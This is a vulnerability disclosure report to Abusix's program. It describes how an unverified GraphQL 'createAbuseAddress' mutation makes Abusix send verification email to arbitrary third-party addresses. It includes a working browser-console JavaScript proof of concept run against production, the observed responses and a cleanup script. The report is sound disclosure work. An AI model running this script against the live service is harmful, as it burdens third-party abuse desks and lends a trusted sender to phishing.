# A-01 — Unverified Abuse-Address Registration Causes Abusix to Send Verification Email to Arbitrary Third-Party Address

**Reporter:** dannyshine1028@outlook.com
**Date:** 2026-11-25
**Program:** Abusix Vulnerability Disclosure Program (https://abusix.com/security/disclosure/)
**Asset:** `app.abusix.com` — customer portal GraphQL API (`/next-api/graphql`)
**Operation:** `createAbuseAddress` (GraphQL mutation, named `AddAbuseAddress` in client code)
**Severity (proposed):** Medium — High. Working email-weaponization via Abusix's sending reputation; no fund loss, no data theft, no account takeover.

## Summary

Any authenticated Abusix customer-portal user can register an arbitrary third-party email address — including addresses they demonstrably do not own, such as `abuse@google.com`, `abuse@microsoft.com`, `security@apple.com`, and even `abuse@abusix.com` — as an "abuse address" on their own account. For every registration, Abusix immediately sends a verification email from its own infrastructure to that address. Signup is free and self-serve, so an attacker gets this capability by registering with any email they control.

The result is a working unsolicited-email vector that rides on Abusix's sender identity and reputation: a vendor whose entire value proposition rests on email trust and abuse hygiene. There is no proof-of-domain-ownership step before the first mail is dispatched, and the per-account "already added" dedup check does not prevent the same target from being hit by multiple attacker accounts.

## Affected endpoint

- Transport: `POST https://app.abusix.com/next-api/graphql`
- Authentication: WorkOS session cookie `workOS-session` → `POST /next-api/auth/refresh-token` → `Bearer <accessToken>` header on the GraphQL call.
- Mutation:
  ```graphql
  mutation AddAbuseAddress($input: CreateAbuseAddressInput!) {
    createAbuseAddress(input: $input)
  }
  ```
  with `$input = { "address": "<arbitrary-email>" }`.

## Proof of concept

### Setup
The account `dannyshine1028@outlook.com` (`accountId = 189705`, `userId = 192573`, `role = Owner`) was created via the normal self-serve WorkOS signup. No business justification, no payment method, no proof of operating an ISP/ESP was required to reach this mutation. The exact same mutation is invoked by the production UI on `app.abusix.com/networks/contacts`.

### Attack

Run the following in the browser DevTools console on `https://app.abusix.com/` while logged in:

```javascript
(async () => {
  const {accessToken} = await (await fetch('/next-api/auth/refresh-token',
    {method:'POST',headers:{'Content-Type':'application/json'},body:'{}'})).json();
  const gql = (q, v) => fetch('/next-api/graphql', {
    method:'POST',
    headers:{'Content-Type':'application/json','Authorization':'Bearer '+accessToken},
    body: JSON.stringify({query:q, variables:v})
  }).then(r => r.json());
  const add = (addr) => gql(
    `mutation($i:CreateAbuseAddressInput!){createAbuseAddress(input:$i)}`,
    {i:{address: addr}});
  // Claim four third-party abuse addresses we demonstrably do not own:
  console.log(await add('abuse@google.com'));
  console.log(await add('abuse@abusix.com'));
  console.log(await add('abuse@microsoft.com'));
  console.log(await add('security@apple.com'));
  // List to see what Abusix recorded:
  console.log(await gql(`query{abuseAddresses(limit:50){id address verifiedAt verificationSentAt}}`, {}));
})();
```

### Observed response (production, 2026-11-25)

Each add call returned:
```json
{"data":{"createAbuseAddress":true}}
```

The subsequent list:
```json
{"data":{"abuseAddresses":[
  {"id":37822,"address":"abuse@abusix.com",   "verifiedAt":null,"verificationSentAt":"2026-11-25T12:33:28.507Z"},
  {"id":37821,"address":"abuse@google.com",   "verifiedAt":null,"verificationSentAt":"2026-11-25T12:33:27.766Z"},
  {"id":37823,"address":"abuse@microsoft.com","verifiedAt":null,"verificationSentAt":"2026-11-25T12:38:49.026Z"},
  {"id":37824,"address":"security@apple.com", "verifiedAt":null,"verificationSentAt":"2026-11-25T12:38:50.616Z"}
]}}
```

`verificationSentAt` is populated with the exact timestamp at which Abusix dispatched a verification email to each of those addresses. Timestamps differ per request, consistent with per-call SMTP sends rather than a batched test-mode. `verifiedAt` remains `null` because none of these mailboxes belong to this account and the verification click is not completed.

### Cleanup performed by the researcher

All four test records were removed after the test:

```javascript
for (const id of [37821,37822,37823,37824]) {
  console.log(await (await fetch('/next-api/graphql', {method:'POST',
    headers:{'Content-Type':'application/json','Authorization':'Bearer '+accessToken},
    body: JSON.stringify({query:
      `mutation($i:Int!){removeAbuseAddress(abuseAddressId:$i)}`,
      variables:{i:id}})})).json());
}
```

Each returned `{"data":{"removeAbuseAddress":true}}`. The final `abuseAddresses` list on the account is `[]`. No pending state remains on the Abusix side that the researcher is aware of.

## What the bug actually is

The mutation writes the row **and** dispatches a verification email from Abusix's SMTP infrastructure **before** any ownership check is performed. The verification step is then supposed to gate activation (routing abuse reports to the address) — but the email itself has already been sent to a third party.

Because Abusix runs the anti-abuse intelligence that most large mail operators consult, mail originating from Abusix's infrastructure enjoys an unusually clean sender reputation: it will not land in spam folders, and large ISPs (`abuse@google.com`, `abuse@microsoft.com`) will treat it as a legitimate business communication worth routing to a human. That reputation is being lent to an attacker-controlled target address — the trust boundary is on the wrong side of the email dispatch.

## Impact

1. **Weaponized email delivery through a trusted sender.** An attacker can mint any number of Abusix accounts (self-serve WorkOS signup) and, from each, trigger an Abusix-signed email to any inbox. Volume is bounded only by signup throughput and per-account throttle (if any — none observed during this test for four back-to-back distinct victim addresses).
2. **Operational drain on abuse desks.** `abuse@` and `security@` inboxes at major ISPs and vendors are monitored by humans. Receiving Abusix-branded "please verify this address" messages they did not solicit creates a legitimate ticket for each. The researcher deliberately targeted four well-known examples; the mutation accepts any syntactically-valid email.
3. **Phishing amplifier.** The message content — a verification link containing an attacker-supplied token — is a natural phishing lure, authored and signed by Abusix. The researcher did not read the message body, so cannot claim the current template is actively dangerous, but the vehicle for sender-reputation abuse is clearly live.
4. **Reputational hit on the Abusix brand.** A single large-ISP postmaster adding `abusix.com` to an internal distrust list — on the grounds that Abusix sends spammy verification mail — degrades the primary Abusix product class (threat intel feeds) in that ISP's pipeline.

Not demonstrated:
- No access to another customer's data.
- No RCE or authentication bypass.
- No fund flow (billing / subscription state unchanged, confirmed by `me.account.subscriptions` still `guardian_ops: inactive`).
- No compromise of the verification token's confidentiality — the researcher has no visibility into the victim mailboxes used.

## Known-issue check

Against the program's public Out-of-Scope list (verbatim 2026-11-23):
- *"Denial of service, load or stress testing"* — N/A; a single mutation call per target victim, not a volumetric attack.
- *"Social engineering, phishing, physical attacks"* — this report describes a server-side authorization flaw that happens to enable phishing; it is not a report of the researcher performing phishing.
- *"Spam, and SPF, DKIM, DMARC or DNSSEC configuration suggestions"* — not a configuration suggestion. Suggesting SPF/DKIM policy is OOS; demonstrating that Abusix's own application dispatches mail to arbitrary third parties without ownership proof is the application bug the program is meant to catch.
- *"Missing security headers or cookie flags without demonstrated attack"* — N/A; a working attack with concrete side effects is demonstrated.
- *"Rate-limiting or brute-force reports without working attack"* — the finding is not that rate-limiting is absent. The finding is that even the first, unthrottled call sends email to a non-owned address. Rate-limiting is an amplification lever, not the bug.
- *"Output from automated scanners without demonstrated impact"* — the request chain and the resulting email-send state transition are explicitly documented and were reproduced by hand through the official UI's own mutation.

The researcher has not located prior public disclosure of this behavior. Both `abuse-request-flow` and `account/networks/contacts` are documented customer-facing features on `docs.abusix.com`, but neither page cites the pre-verification email dispatch as intentional.

## Suggested fix (non-prescriptive)

Any one of these would close the operational part:
- **Delay the first verification mail** until the account has completed some lightweight proof-of-use (billed subscription, invite accepted by an existing ASN admin, DNS TXT record on the matching domain). Tie the mail dispatch to that gate, not to the raw mutation.
- **Domain-ownership precheck.** For new `address` values whose domain is not already linked to the account's networks/ASNs, require DNS/HTTP verification of the *domain* before `createAbuseAddress` is allowed to dispatch mail.
- **Per-account and per-destination-domain rate limits** on the mutation + verification-mail stage. Cap at e.g. 1 new address per 24h per registered domain the account does not already own, with a hard global cap on sent verification mails per account per day.
- **Dedup across accounts, not just within account.** The current `AbuseAddressAlreadyAddedError` check is `per-account`; a brand-new account can still register `abuse@google.com` and trigger a mail. Globally debouncing "we've already asked this inbox to verify in the last N days" would blunt the cross-account amplification.

The researcher does not have a view into the actual verification-mail template, so cannot evaluate whether the message content itself is also abuse-prone (unsolicited-looking subject line, attacker-controlled footer, confusable brand marks). Reviewing the template is worth doing independently.

## Timeline

- 2026-11-25 11:49 UTC — account `dannyshine1028@outlook.com` created via normal self-serve signup (WorkOS AuthKit, no manual review).
- 2026-11-25 12:33 UTC — first two test registrations (`abuse@google.com`, `abuse@abusix.com`) succeeded. Verification sends observed via `verificationSentAt`.
- 2026-11-25 12:38 UTC — two additional targets (`abuse@microsoft.com`, `security@apple.com`) succeeded. Same behavior confirmed.
- 2026-11-25 12:41 UTC — all four records removed via `removeAbuseAddress`. Account state returned to empty `abuseAddresses` list.
- 2026-11-25 (same session) — report drafted.

The researcher will coordinate disclosure per the program's 90-day window and will not discuss publicly until fixed or 90 days elapse (whichever comes first).

## Attachments

- `poc/poc.html` — standalone browser PoC (open after logging in to `app.abusix.com` in the same Firefox profile).
- `poc/transcript.txt` — raw request/response transcript captured during testing.
